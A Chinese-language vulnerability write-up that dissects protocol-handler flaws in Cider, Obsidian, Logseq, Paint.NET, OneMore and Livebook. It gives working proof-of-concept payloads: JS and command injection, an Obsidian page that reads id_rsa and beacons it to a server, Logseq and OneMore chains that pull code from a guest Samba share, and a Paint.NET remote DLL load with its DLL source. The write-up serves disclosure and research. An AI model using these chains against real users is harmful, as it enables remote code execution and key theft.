#### Cider

[Cider](https://github.com/ciderapp/Cider) 是個跨平台的第三方桌面版 Apple Music，一樣是基於 Electron 開發的。

一開始一樣是先從讀 code 開始，追一下可以找到這個 [LinkHandler](https://github.com/ciderapp/Cider/blob/723a9e4df3d35177e695277c5026ec8815d67464/src/main/base/app.ts#L165) 。其中的第一個 if 長這樣:

```javascript
if (arg.includes("auth")) {
  const authURI = arg.split("/auth/")[1];
  if (authURI.startsWith("lastfm")) {
    // If we wanted more auth options
    console.log("token: ", authURI.split("lastfm?token=")[1]);
    utils
      .getWindow()
      .webContents.executeJavaScript(`ipcRenderer.send('lastfm:auth', "${authURI.split("lastfm?token=")[1]}")`)
      .catch(console.error);
  }
}
```

這邊 `arg` 是 protocol handler 所處理的 url，而經過一些處理之後會和 string concat 後傳入 `executeJavaScript` ，所以這邊有個很明顯的 code injection。所以理論上 `cider://auth/lastfm?token=""+alert(123)+""` 應該要能彈出一個 alert 才對。在 win+R 中輸入也真的能成，但從瀏覽器中觸發時就會失敗。

遇到這種問題時可以直接用前面的方法透過 DevTools 下斷點，或是用 ProcMon 直接去看它到底傳了什麼進去。很快就會發現原來是 `"` 這個字元屬於 url 中需要 encode 的字元之一，所以至少這邊沒辦法從瀏覽器觸發。然而如果再稍微多往下看一下會發現這行 [js](https://github.com/ciderapp/Cider/blob/723a9e4df3d35177e695277c5026ec8815d67464/src/main/base/app.ts#L223):

```javascript
utils.getWindow().webContents.executeJavaScript(`app.appRoute('${arg.split("//")[1]}')`);
```

顯然又是個 code injection，不過這次的 string 是用 `'` 包圍的，所以 `cider://'+alert(1)+'` 才能觸發 alert，而同時 `'` 在 url 中是不需要 encode 的，所以這個就能從瀏覽器觸發了。不過主要和它實作的原理有關，在觸發 protocol handler 時需要 Cider 已經是在開啟的狀況下才能觸發。

這次雖然很容易就執行 js 了，但用 DevTools 看會發現它沒有 `require` 可以使用，所以可以去看看它的 `webPreferences` 部分是 [怎麼做的](https://github.com/ciderapp/Cider/blob/723a9e4df3d35177e695277c5026ec8815d67464/src/main/base/browserwindow.ts#L335-L346):

```javascript
webPreferences: {
  experimentalFeatures: true,
  nodeIntegration: true,
  sandbox: true,
  allowRunningInsecureContent: true,
  contextIsolation: false,
  webviewTag: true,
  plugins: true,
  nodeIntegrationInWorker: true,
  webSecurity: false,
  preload: join(utils.getPath("srcPath"), "./preload/cider-preload.js"),
},
```

它雖然有開啟 `nodeIntegration` ，但在 `sandbox: true` 啟用的狀況下 `nodeIntegration` 自然是沒用的。而 `contextIsolation` 有沒有開只代表 preload script 和 page 部分有沒有分開而已。

在這種情況下原則上只能透過它 preload/ipc 功能看看有沒有什麼功能能利用，或是透過打 v8 renderer exploit 才有機會繞過 sandbox。這邊當然是先從簡單的 preload/ipc 開始找找看有沒有能利用的功能，例如它 [preload script](https://github.com/ciderapp/Cider/blob/723a9e4df3d35177e695277c5026ec8815d67464/src/preload/cider-preload.js#L1) 就直接把 `ipcRenderer` 給你了，檢查 `window.ipcRenderer` 也確實存在。

所以目前的目標是找找看 main process 處理 ipc message 的地方有沒有什麼功能有機會利用，這部分可以透過直接在 codebase 中搜尋 `ipcMain` ，找到 `ipcMain.on` 或是 `ipcMain.handle` 的地方就是了。

找一找會發現它有個從名稱上看起來就很有危險性的 [`get-github-plugin`](https://github.com/ciderapp/Cider/blob/723a9e4df3d35177e695277c5026ec8815d67464/src/main/base/browserwindow.ts#L874-L909) 。它做的是簡單來說就是接受一個 GitHub Repo 的 URL (其實用自己的 server 也行)，然後下載檔案後存到 Cider 的 plugins 資料夾中。而它的 [plugin](https://github.com/ciderapp/Cider/blob/723a9e4df3d35177e695277c5026ec8815d67464/src/main/base/plugins.ts) 機制基本上就是直接當成 node module require 進來，所以只要能安裝 plugin 就是 RCE 了。

這邊具體來說是建一個 repo 包含 `package.json` ，裡面是 `{"main": "index.js"}` ，然後 `index.js` 裡面放想執行的 node.js code 即可。接下來就是透過 protocol handler 觸發 code injection，執行以下程式碼即可:

```javascript
ipcRenderer.invoke('get-github-plugin','https://github.com/USER/REPO')
// will be downloaded to %AppData%\Cider\Plugins\gh_.....
// wait for a while
ipcRenderer.invoke('relaunchApp')
```

這邊之所以要用 `relaunchApp` 是因為 plugin 要重新啟動後才會載入，所以配合起來就能馬上執行 plugin 了。

#### Obsidian

[Obsidian](https://obsidian.md/) 是個基於 Electron 的閉源筆記軟體，而官方的文件 [Using Obsidian URI](https://help.obsidian.md/Advanced+topics/Using+Obsidian+URI) 也說明了一些基本的使用方法:

-   `obsidian://new?content=123` 新增一個 note 以 `123` 做為內容
-   `obsidian://hook-get-address?x-success=SUCCESS_URI&x-error=FAILED_URI`
-   …

要分析 Obsidian 的方法也和前面很類似，透過 DevTools 動態 debug 或是直接 unpack source code 出來看都行。Obsidian 要除錯 renderer 的部分很簡單，只要按 Ctrl-Shift-I 就能打開了。

靜態分析的部分稍微有點不同，因為 unpack `app.asar` 會發現它只有一個檔案，不過內容並沒有任何混淆也沒有 minify，所以直接讀 code 可知它其實是動態另外抓取 `obsidian.asar` 到另一個目錄 (Windows 下是 `%LocalAppData%/Obsidian`)，然後再讓 Electron 載入 `obsidian.asar/main.js` 執行。所以要另外抓那個檔案再 unpack 才能看到它 main process 究竟執行了什麼。(如果要找不同版本的 `obsidian.asar` 可以到 [這邊](https://github.com/obsidianmd/obsidian-releases/releases) 下載)

unpack 之後看 `main.js` 應該是個 minified 的檔案(1.2.8 之前沒有 minify)，一樣從 `second-instance` 或 `open-url` 開始找，最後會看到它把資料傳給 renderer 中的 `OBS_ACT` 函數。而 renderer 部分所執行的 code 其實也就在 `obsidian.asar/app.js` 中而已，不過最好還是用 DevTools 找到 `OBS_ACT` 的地方下斷點會比較好 debug。

然後讀一下和那相關的 code 很快就能發現相關的 handler 都有用 `registerObsidianProtocolHandler` 註冊，所以主要就 `open` `search` `new` 等主要的幾個 action 而已。

其中有個 `hook-get-address` 可以讓外部應用程式取得當前開啟檔案的一些相關資訊，其相關程式碼如下:

```javascript
i.registerObsidianProtocolHandler("hook-get-address", (function(e) {
    var t = i.getActiveFile();
    if (t) {
        if (!h(e, t)) {
            var n = i.app.getObsidianUrl(t);
            Et("[".concat(t.basename, "](").concat(n, ")"))
        }
    } else
        e.hasOwnProperty("x-error") && window.open(YU.addQuery(e["x-error"], {
            errorCode: "NotFound",
            errorMessage: "No file is open at the moment"
        }))
}
))
```

看到這段 code，熟悉 XSS 的人應該會注意到 `window.open` 是個常見的 XSS sink 之一，因為 `window.open('javascript:...')` 在瀏覽器中是能觸發 XSS 的。

然而如果用 `obsidian://hook-get-address?x-error=javascript:alert(1)` 會發現它根本沒有效果。甚至是直接在 Console 輸入 `window.open('javascript:alert(1)')` 都沒有效果。這實際上是因為 Electron 是允許開發者透過 [`setWindowOpenHandler`](https://www.electronjs.org/docs/latest/api/web-contents#contentssetwindowopenhandlerhandler) 接管 `window.open` 的行為的。

所以在 `obsidian.asar/main.js` 中可以搜尋到這部份的 handler，然後它判斷過一些東西之後最後會接到 `shell.openExternal` 的部分。不過它在開啟前會先判斷 protocol 安不安全，不安全的話就會彈 popup 詢問是否要開啟。之所以要這麼做的原因是 `shell.openExternal('file://C:/Windows/System32/calc.exe')` 是會彈出計算機的，所以允許任意開啟任意 path 其實是不安全的。它之所以會有這個 warning 應該就是因為之前有這個 report 的緣故: [Possible remote code execution through obsidian:// URI scheme](https://forum.obsidian.md/t/possible-remote-code-execution-through-obsidian-uri-scheme/39743/3) 。

所以在排除掉這個 `hook-get-address` 後，所有可能 handler 中看起來最有趣的也只有 `obsidian://new?content=...` 而已，因為如果能 XSS 的話也是能利用 nodeIntegration 有開的性質去 RCE。

直接在 `obsidian.asar/app.js` 中搜尋一下可發現它有使用 DOMPurify 來做過濾，所以在一般 markdown/html 層面直接 XSS 基本上是不可能的，除非有 0day。然而 Obsidian 其實不是只支援 markdown 而已，它還能透過 MathJax 顯示一些數學公式，而 MathJax 預設有包含一個 [html extension](https://docs.mathjax.org/en/latest/input/tex/extensions/html.html) 可以讓你插入一些 href，所以可以透過 `\href{javascript:require('child_process').exec('calc')}{\text{click me}}` 弄一個連結，點下去時就會觸發 XSS to RCE。 (已在 [v1.3.4](https://obsidian.md/changelog/2023-05-24-desktop-v1.3.4/) 修復)

不過這個實際上還是不夠理想，還是想找找有沒有什麼直接不用 user interaction 直接 XSS 的方法，首先可以看到它所使用的 DOMPurify config 是:

```javascript
var aT = {
    ALLOW_UNKNOWN_PROTOCOLS: !0,
    RETURN_DOM_FRAGMENT: !0,
    FORBID_TAGS: ['style'],
    ADD_TAGS: ['iframe'],
    ADD_ATTR: ['frameborder', 'allowfullscreen', 'allow', 'data-tooltip-position']
}
```

最主要的地方是它允許了 iframe，而 iframe 能做什麼呢? 這邊主要要先來了解一下 Obsidian 是怎麼在 renderer 顯示介面的。直接在 Devtools 看可知當前 `location.href` 是 `app://obsidian.md/index.html` ，而這個 `app:` 一看就很不一樣。

Obsidian 之所以能這樣做是因為 Electron 提供的一些能讓你自己定義 protocol 的 api，例如 [registerFileProtocol](https://www.electronjs.org/docs/latest/api/protocol#protocolregisterfileprotocolscheme-handler-deprecated) 就是其中之一。在 `obsidian.asar/main.js` 中也能找到這段 code:

```javascript
function isUncPath(path) {
    return typeof path === 'string' && /^[\\\/]{2,}[^\\\/]+[\\\/]+[^\\\/]+/.test(path);
}

protocol.registerFileProtocol('app', (req, callback) => {
    let url = req.url;
    let noframe = false;
    // Strip query and hash components
    if (url.indexOf('?') > 0) {
        url = url.substr(0, url.indexOf('?'));
    }
    if (url.indexOf('#') > 0) {
        url = url.substr(0, url.indexOf('#'));
    }
    let isAppUrl = url.indexOf(APP_URL_ROOT) === 0;
    if (isAppUrl) {
        url = decodeURIComponent(url.substr(APP_URL_ROOT.length));
        url = path.resolve(path.join(RES_PATH, url));
        // Disallow path traversal on the app resource origin
        if (url.indexOf(path.resolve(RES_PATH)) !== 0) {
            url = '';
        }
        // Disallow iframing anything in obsidian's app path
        noframe = true;
    }
    else if (url.indexOf(FILE_ROOT) === 0) {
        url = decodeURIComponent(url.substr(FILE_ROOT.length));
        if (!isWin) {
            url = '/' + url;
        }
        url = path.resolve(url);
        // Disallow framing if the path is a UNC path
        if (isUncPath(url)) {
            noframe = true;
        }
    }

    // Don't allow iframes from different origins to access local files
    let referrer = req.referrer;
    if (referrer && referrer.indexOf(PROTOCOL) !== 0) {
        noframe = true;
        url = '';
    }

    let headers = {};
    if (noframe) {
        headers['X-Frame-Options'] = 'DENY';
    }
    callback({ path: url, headers });
});
```

其中 `APP_URL_ROOT` 和 `FILE_ROOT` 分別是 `app://obsidian.md/` 和 `app://local/` 。簡單來說 `app://obsidian.md/` 是為了讓 Obsidian 讀取它自己的一些資源檔案的，而 `app://local/` 是為了讀取任意 local file 的(但禁止了 UNC Path)。

但這邊有個很大的問題，就是 Electron 似乎預設就會給這種自訂的 protocol 的 response 加上 `Access-Control-Allow-Origin: *` ，而同時我們又能在 Obsidian 中載入任何 iframe，那不就代表可以從網站上直接 fetch 任何 local 檔案的意思嗎?

實際上操作起來會發現 `fetch` 說它不支援這種 custom protocol，但舊式的 `XMLHttpRequest` 完全沒有問題，所以這樣可以達成任意讀檔。例如下面這個展現了在已知 username 的情況下去讀 `id_rsa`:

```html
<script>
    if (navigator.userAgent.includes('obsidian/')) {
        const xhr = new XMLHttpRequest()
        xhr.onload = () => {
            console.log(xhr.responseText)
            navigator.sendBeacon(`${location.protocol}//${location.host}/report`, xhr.responseText)
        }
        xhr.open('GET', 'app://local/C:/Users/maple3142/.ssh/id_rsa')
        xhr.send()
    } else {
        const html = `<iframe src="${location.href}"></iframe>`
        location = 'obsidian://new?content=' + encodeURIComponent(html)
    }
</script>
```

不過這個洞 Obsidian 也在我回報後也在版本 [v1.2.8](https://obsidian.md/changelog/2023-05-03-desktop-v1.2.8/) 修好了，它修法也很簡單，就是把 `FILE_ROOT` 變成隨機生成的字串而已: `let FILE_ROOT = PROTOCOL + genUid(36) + '/';`。

#### Logseq

[logseq](https://logseq.com/) 也是個基於 Electron 的開源筆記軟體，不過它比較特別的一點是它使用的既非 JavaScript 也非 TypeScript，而是一個能編譯成 JavaScript 的 Lisp 方言 [ClojureScript](https://clojurescript.org/) 。

雖然使用的語言不一樣，不過一樣是從搜尋 `open-url` 之類的關鍵字開始，然後可以找到 [`open-url-handler`](https://github.com/logseq/logseq/blob/1696081bed817c683c03219dee40da4505a02f52/src/electron/electron/core.cljs#L49-L61) ，裡面就是判斷如果 protocol 是 `logseq:` 則進入 [`logseq-url-handler`](https://github.com/logseq/logseq/blob/1696081bed817c683c03219dee40da4505a02f52/src/electron/electron/url.cljs#L88-L106) 繼續處理。在裡面能找到它會根據 url host 判斷怎麼處理，而其中 `x-callback-url` 部分會進入 [`x-callback-url-handler`](https://github.com/logseq/logseq/blob/1696081bed817c683c03219dee40da4505a02f52/src/electron/electron/url.cljs#L61-L86) ，裡面唯一的選項就是 pathname 為 `/quickCapture` 的操作，並同時接受一些參數。

測試 `logseq://x-callback-url/quickCapture?url=a&title=b&content=**c**` 可知它真的會在 logseq 中插入內容，然後再點一下其他地方它就會把這個內容當作 markdown render 出來。或是使用 `logseq://x-callback-url/quickCapture?url=a&title=b&content=**c**&append=false&page=peko` 就會在名稱為 `peko` 的這個頁面中插入內容，但不會開啟那個目標頁面。只有在使用者自己點開那個頁面時才會 render，這個在利用時比較能隱藏 payload。

現在既然能插入 markdown 了，想找的自然是能不能 XSS。找一下可以找到這個 [DOMPurify config](https://github.com/logseq/logseq/blob/1696081bed817c683c03219dee40da4505a02f52/src/main/frontend/security.cljs#L5-L7):

```clojure
(def sanitization-options (clj->js {:ADD_TAGS ["iframe"]
                                    :ADD_ATTR ["is"]
                                    :ALLOW_UNKNOWN_PROTOCOLS true }))
```

可知它一樣允許 iframe，也一樣有支援任何未知的 protocol 作為 src/href 等 attributes 的值，這個部分直接看 [DOMPurify](https://github.com/cure53/DOMPurify/blob/5e24d1ffc86141b82a5468909a52d50cdbd2f949/src/purify.js#L1168-L1173) 可知它在此時允許的是任何 `data:` 和 `javascript:` 之外的 url。例如 `<iframe src="file://C:/Users/.../Downloads/xxx.html">` 這種是可以過的。

同時使用 DevTools 檢查一下可知 logseq 的 renderer 也是使用 `file://` 去載入 resources 中的 html 的，這邊和前面 Obsidian 使用 `app://obsidian.md/index.html` 這種做法很不一樣，在這種情況下是能造成安全問題的。

這邊的問題在於 Chromium 和 Electron 在處理 `file://` 這種 protocol 的時候在處理 origin 上有個很大的不同。前者對於 `file://` 載入的檔案一律是給它一個獨立的 opaque origin (`window.origin === 'null'`)，而兩個不同檔案所代表的 opaque origin 是不同的 origin，所以會被 Same-origin policy 所隔離。然而 Electron 對於 `file://` 載入的檔案一律是給 `window.origin === 'file://'` ，也就是說組成 origin 的 tuple 是 `('file://', null, null, null)` ，因此 **任兩個 `file://` 載入的頁面在 Electron 中是 same-origin 的**。

> 不清楚 origin 到底是什麼的可以閱讀 [忍術！把 same site 變 same origin 之術！](https://blog.huli.tw/2022/01/16/same-site-to-same-origin-document-domain/)

這邊可以在 local 建立一個 html 去存取 `top.location.href`:

```html
<script>
alert(top.location.href)
</script>
```

然後在 logseq 中使用 `<iframe src="file://..."></iframe>` 將它載入進來，會發現它確實能成功。但如果是在 local 建立另一個 html 裡面放 iframe，然後在 Chrome 中開啟的話則會失敗，而 console 會有 error 顯示說這違反了 Same Origin Policy。

因此現在只要能控制 `file://` 下某個檔案的內容，就有機會利用這個機制存取到 logseq 所能碰到的一些 IPC 權限了。這邊有一個比較通用的作法是利用現代瀏覽器在 **下載檔案時預設不用經過確認** 的這個特性，利用瀏覽器強制下載檔案到使用者的 Downloads 資料夾中，此時如果 username 已知則我們也就知道下載的檔案在 file system 上的 path，所以就能透過 `file://` 讓它載入進 iframe 中了。不過 username 需要是已知的這部分基本上繞不過，原則上只能用猜的而已。

不過在 Windows 環境下有個更好的解決方案可以不用猜 username，就是利用 UNC Path 去連接 Samba server。例如 `\\1.2.3.4\s\test.html` 這個 path 在 Windows 上會讓作業系統去連接 1.2.3.4 的 Samba server，然後嘗試開啟 `s` 這個 share 中的 `test.html` 。而這個 path 在 `file:` protocol 的 url 下也能以 `file://1.2.3.4/s/test.html` 的形式表達出來。因此我們只要設定一個不用驗證就能登入的 Samba server，然後讓 iframe 去載入它就可以穩定的在 iframe 中以 `file://` origin 載入任何可控的內容了。

現在已經能透過 `top` 存取了 top window，所以可以看看 logseq 的 [`webPreferences`](https://github.com/logseq/logseq/blob/888f9b9627ece1a6dea0f24f114caf14bc20876c/src/electron/electron/window.cljs#L37-L49) ，知道說沒有 `nodeIntegration` 但有 `preload` 和 `contextIsolation` ，所以這個情況下的目標是看看 IPC 有沒有什麼能利用的點。

從 [preload.js](https://github.com/logseq/logseq/blob/888f9b9627ece1a6dea0f24f114caf14bc20876c/resources/js/preload.js) 可知它會提供一個 `apis` 的物件提供類似 `ipcRenderer` 的功能，所以基本上任何 `ipcMain` 有處理的東西都能碰到。查一下 `ipcMain` 可以在 [這邊](https://github.com/logseq/logseq/blob/888f9b9627ece1a6dea0f24f114caf14bc20876c/src/electron/electron/handler.cljs#L708-L725) 找到一個 handle `main` channel 的地方 (和 preload 的 `doAction` 對應)，它做的事基本上就是根據傳入參數再另外 dispatch 到其他 handler 去。

在同個檔案讀一讀其他的 handler 可看到有個從名字看來就很有趣的 [`runCli`](https://github.com/logseq/logseq/blob/888f9b9627ece1a6dea0f24f114caf14bc20876c/src/electron/electron/handler.cljs#L463-L479) ，接受 `command` `args` 和 `returnResult` 三個額外的參數，然後呼叫 [`shell/run-command-safely!`](https://github.com/logseq/logseq/blob/888f9b9627ece1a6dea0f24f114caf14bc20876c/src/electron/electron/shell.cljs#L48-L53) 去執行指令。而這個 `run-command-safely!` 在執行指令前會先檢查指令是否存在之後再檢查是否屬於白名單中的指令: `{"git" "pandoc" "ag" "grep" "alda"}` 。若存在則再呼叫 [`run-command!`](https://github.com/logseq/logseq/blob/888f9b9627ece1a6dea0f24f114caf14bc20876c/src/electron/electron/shell.cljs#L23) 函數執行指令。執行的部分長這樣:

```clojure
(child-process/spawn (str command " " args)
                     #js []
                     #js {:shell true :detached false})
```

簡單來說就是直接 concat `command` 和 `args` 然後讓 shell 執行這條指令，所以白名單其實沒太大的作用，因為直接在 `args` 用 command injection 繞過就行了。所以只要從 js 呼叫 `top.apis.doAction(['runCli',{command:'git',args:'|| calc'}])` 就能彈出計算機了。

最後在某個 Samba server 上放以下的 html:

```html
<script>
    top.apis.doAction(['runCli',{command:'git',args:'|| calc'}])
</script>
```

然後另外在某個網頁放以下的 html:

```html
<script>
    location =
        'logseq://x-callback-url/quickCapture?url=a&title=b&content=' +
        encodeURIComponent(`<iframe src="file://SAMBA_SERVER_IP/SHARE_NAME/exp.html"></iframe>`) +
        '&page=quick%20capture&append=false'
</script>
```

之後在某台有裝 git 和 logseq 的 Windows 電腦上瀏覽以上頁面，允許開啟 logseq 後就會在 `card` 頁面出現指向 samba server 的 iframe，之後某天使用者只要點開了 `quick capture` 頁面就會自動彈出計算機出來。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ac25d8088d66eec9.gif)

如果不求 payload 的隱蔽性也可以把 `append` 改 `true` ，得到這樣的結果:

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/90f1d46d883394db.gif)

### 非 Electron 應用程式

#### Paint.NET

從這邊開始會介紹一些不是 Electron 的範例來介紹，例如 Paint.NET 就是 Windows 下的一個桌面軟體，基於.NET 寫成的一個進階版小畫家。用 URLProtocolView 可以看到它有在系統上註冊 `paintdotnet:` 的 protocol handler。

Paint.NET 並不是個開源軟體，不過它是.NET 寫成的，所以可以利用 dnSpy 或是 ILSpy 反編譯看看。在安裝目錄下有很多的 dll 和一個檔案很小的 `paintdotnet.exe` ，直接把 exe 用 dnSpy 打開只能看到它是個 PE 檔案，什麼程式碼都看不到。在同個資料夾底下還有個相對大的 dll `paintdotnet.dll` ，用 dnSpy 打開就能看到很多 C# 的 class 了，所以可知它主要的程式都在這個 dll 中。

dnSpy 中在左側 Assembly Explorer 中的 `paintdotnet.dll` 上點右鍵 > Go To Entry Point 就能幫你找到 `Main` 的位置了。一開始可以看到它會把 protocol handler 傳入的 url prefix strip 之後和一般參數放一起。

```csharp
// Token: 0x060000A7 RID: 167 RVA: 0x00467720 File Offset: 0x00467720
private Program(string[] args)
{
    this.args = Program.ProcessArgs(args);
}

// Token: 0x060000A8 RID: 168 RVA: 0x00467734 File Offset: 0x00467734
private static string[] ProcessArgs(string[] args)
{
    List<string> newArgs = new List<string>(args.Length);
    foreach (string arg in args)
    {
        if (arg.StartsWith("paintdotnet:", StringComparison.InvariantCultureIgnoreCase))
        {
            string unprefixedArg = arg.Substring("paintdotnet:".Length);
            if (!string.IsNullOrWhiteSpace(unprefixedArg))
            {
                newArgs.Add(unprefixedArg);
            }
        }
        else
        {
            newArgs.Add(arg);
        }
    }
    return newArgs.ToArrayEx<string>();
}
```

之後到 `Start()` 的地方會開始一一處理不同的參數:

```csharp
public void Start()
{
    string[] remainingArgs = this.args;
    Program.InitializeCleanupManager();
    Program.ProcessUrlDecodePrefix(remainingArgs, out remainingArgs);
    Program.ProcessSetEnvArgs(remainingArgs, out remainingArgs);
    Program.ProcessAttachDebuggerBanner(remainingArgs, out remainingArgs);
    Program.ProcessWaitOnProcessHandleArg(remainingArgs, out remainingArgs);
    using (Program.EnableSystrace(remainingArgs, out remainingArgs))
    {
        Program.EnableProfileGuidedOptimization(remainingArgs, out remainingArgs);
        Program.ProcessDxgiDebugArg(remainingArgs, out remainingArgs);
        Program.ProcessDirect3D11DebugArg(remainingArgs, out remainingArgs);
        Program.ProcessDirect2DDebugLevelArg(remainingArgs, out remainingArgs);
        Program.EnableWpfEnvironmentVariableWorkaround();
        // ...
```

`ProcessUrlDecodePrefix` 就是把所有以 `url:` 開頭的參數做 url decode，例如 `url:%2F%22` -> `/"` 。而第二個 `ProcessSetEnvArgs` 就很有趣了:

```csharp
private static void ProcessSetEnvArgs(string[] args, [Nullable(new byte[]
{
    2,
    1
})] [NotNullIfNotNull("args")] out string[] remainingArgs)
{
    remainingArgs = args;
    List<KeyValuePair<string, string>> environmentVars = null;
    for (;;)
    {
        string setEnvArgArg;
        remainingArgs = Program.TryRemoveArg(remainingArgs, "/setenv:", out setEnvArgArg);
        if (setEnvArgArg == null)
        {
            break;
        }
        int separatorIndex = setEnvArgArg.IndexOf('=', StringComparison.InvariantCulture);
        if (separatorIndex != -1)
        {
            string key = setEnvArgArg.Substring(0, separatorIndex);
            string value = setEnvArgArg.Substring(separatorIndex + 1);
            if (environmentVars == null)
            {
                environmentVars = new List<KeyValuePair<string, string>>();
            }
            environmentVars.Add(new KeyValuePair<string, string>(key, value));
        }
    }
    if (environmentVars != null)
    {
        string commandLine = ProcessUtil.CreateCommandLineFromArgs(remainingArgs);
        ProcessStartInfo startInfo = new ProcessStartInfo(Application.ExecutablePath, commandLine);
        startInfo.UseShellExecute = false;
        startInfo.CreateNoWindow = true;
        foreach (KeyValuePair<string, string> keyValuePair in environmentVars)
        {
            string text;
            string text2;
            keyValuePair.Deconstruct(out text, out text2);
            string key2 = text;
            string value2 = text2;
            startInfo.Environment[key2] = value2;
        }
        using (Process process = Process.Start(startInfo))
        {
            process.WaitForExit();
            throw new ExitProgramDirectiveException(process.ExitCode);
        }
    }
}
```

簡單來說這邊會處理 `/setenv` 這種參數，例如 `/setenv:A=B` 形式的參數代表設置環境變數 `A` 為 `B` 然後重啟當前的 executable，也就是 `paintdotnet.exe` 。配合 protocol handler 中的 url 參數中不能有空白，代表我們這邊最多能透過 `paintdotnet:/setenv:A=B` 設定最多一個環境變數，這樣有辦法 RCE 嗎?

我這邊用的方法是透過 `gci env:*` 去列出所有一般 Windows 環境下會有的環境變數，然後透過前面提到過的 Process Monitor 去監測看看 `paintdotnet.exe` 會不會根據環境變數產生某些行為的改變。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/bb89b2c76b15a905.png)

我這邊就以 `peko` 作為一個正常情況下應該不會出現的值，然後利用 `/setenv` 試過所有的環境變數後發現修改 `SystemRoot` 能造成一些奇怪的行為。透過把 `SystemRoot` 設為 `C:\peko` 發現它會嘗試去載入這些 DLL:

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/d285d7638f90513d.png)

所以合理推測是它會嘗試去載入 `%SystemRoot%\System32\???.dll` ，所以我就自己編譯一個 DLL 放到某個已知的資料夾的 `System32` 底下:

```c
#include <windows.h>

BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        LPCTSTR key = TEXT("SystemRoot");
        LPCTSTR val = TEXT("C:\\Windows\\");
        SetEnvironmentVariable(key, val);
        system("calc.exe");
        ExitProcess(0);
    }
    return TRUE;
}
// x86_64-w64-mingw32-gcc dll.c -shared -o windowscodecs.dll
```

然後修改 `SystemRoot` 也真能讓它載入 DLL，所以很自然的就彈出計算機了!這樣代表的是有機會任意載入 file system 上面的 DLL，但只有這樣的話是很難利用的，所以自然會想有沒有方法讓它載入 remote DLL 呢?

結論當然是有，就是透過前面提過的 Samba UNC PATH 就能做到的，只要先架一個允許 guest 的 samba server，且在 share 裡面的 `System32` 資料夾中放 `windowscodecs.dll` ，然後 `/setenv:SystemRoot=\\SAMBA_IP\SAMBA_SHARE` 也能成功讓它載入 dll 來彈計算機。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/b7869429e6963cf8.gif)

POC:

```html
<a id="a" href="javascript:void">click me to open Paint.NET</a>
<script>
    a.onclick = () => {
        location = 'paintdotnet:url:' + encodeURIComponent('/setenv:SystemRoot=\\\\SAMBA_IP\\SAMBA_SHARE')
    }
</script>
```

> 這個修改 SystemRoot 的技巧其實在 [SMBGhost](https://hitcon.org/2020/slides/My%20journey%20on%20SMBGhost.pdf) 中也有用到 (第 64 頁)。

#### OneMore

[OneMore](https://github.com/stevencohn/OneMore) 是個 OneNote 的 plugin，為 OneNote 增加了不少功能。

protocol handler 傳入的 url 會進到 [`CommandService#InvokeCommand`](https://github.com/stevencohn/OneMore/blob/2e20c4d0d408a8fb91141424eb41c63a022e4504/OneMore/Commands/CommandService.cs#L134) ，而它處理過 url 之後再呼叫了 [`CommandFactory#Invoke`](https://github.com/stevencohn/OneMore/blob/2e20c4d0d408a8fb91141424eb41c63a022e4504/OneMore/Commands/CommandFactory.cs#L172) ，透過 reflection 找 `River.OneMoreAddIn.Commands` 底下的 class 看看有哪個可以執行的。例如 `onemore://AboutCommand/` 可以呼叫 [`AboutCommand#execute`](https://github.com/stevencohn/OneMore/blob/2e20c4d0d408a8fb91141424eb41c63a022e4504/OneMore/Commands/Tools/AboutCommand.cs#L19-L25) 。

找一找能發現有個有趣的 command 叫 [`RunPluginCommand`](https://github.com/stevencohn/OneMore/blob/2e20c4d0d408a8fb91141424eb41c63a022e4504/OneMore/Commands/File/RunPluginCommand.cs) ，它做的是簡單來說是 [從 json 載入 plugin](https://github.com/stevencohn/OneMore/blob/main/OneMore/Commands/File/PluginsProvider.cs#L97-L131) 資料，然後根據 json [執行](https://github.com/stevencohn/OneMore/blob/2e20c4d0d408a8fb91141424eb41c63a022e4504/OneMore/Commands/File/RunPluginCommand.cs#L232-L245) plugin，也就是呼叫 external process。

所以只要能讓某個 path 指向一個可控的 json 就等於 RCE 了。這邊當然也可以用 Chrome 自動下載的技巧去達成這件事，但因為 protocol handler 一般的 CWD 都在 System32 都得猜 username 才行。所以這邊最好的方法當然還是透過 UNC Path 去存取 Samba Server 上的 json。

所以最後只需要觸發 `onemore://RunPluginCommand/%5C%5CSAMBA_IP%5CSAMBA_SHARE%5CPLUGIN.json` 就能 RCE 了。

#### Livebook

[Livebook](https://livebook.dev/) 一個用 Elixir 寫的類似 Jupyter Notebook 的軟體，且有提供能在本機安裝 Desktop 版本可下載。

在 Windows 上它從一個 C# 寫的 [handler](https://github.com/livebook-dev/livebook/blob/v0.9.2/rel/app/windows/Livebook.cs) 開始，將 url 透過和 Elixir 溝通的 api 傳進這個 [handler](https://github.com/livebook-dev/livebook/blob/v0.9.2/lib/livebook_app.ex#L20-L23) 中。它所呼叫的 [`open`](https://github.com/livebook-dev/livebook/blob/v0.9.2/lib/livebook_app.ex#L31-L55) 函數看起來是透過語言提供的 pattern matching 相關功能實作的，然而它在 match `livebook:` url 時是這樣 match 的:

```elixir
defp open("livebook://" <> rest) do
  "https://#{rest}"
  |> Livebook.Utils.notebook_import_url()
  |> open()
end
```

這邊有的問題就是 protocol handler 的 url 並沒有要求 `//` 一定要存在，所以若 url 是 `livebook:...` 的話就不會進到這邊，而改進到它 default handler 中:

```elixir
defp open(url) do
  Livebook.Utils.browser_open(url)
end
```

而它 [`browser_open`](https://github.com/livebook-dev/livebook/blob/v0.9.2/lib/livebook/utils.ex#L313-L339) 在 Windows 所做的事就是把 url 中的 `&` 換成 `^&` ，然後透過 `["cmd", "/c", "start", "livebook:..."]` 開啟這個 url。在正常情況下它會把它當成 `livebook:` 的 url 所以再打開一次 Livebook，這樣就形成了一個 `cmd -> livebook -> cmd -> livebook -> ...` 的無窮迴圈。

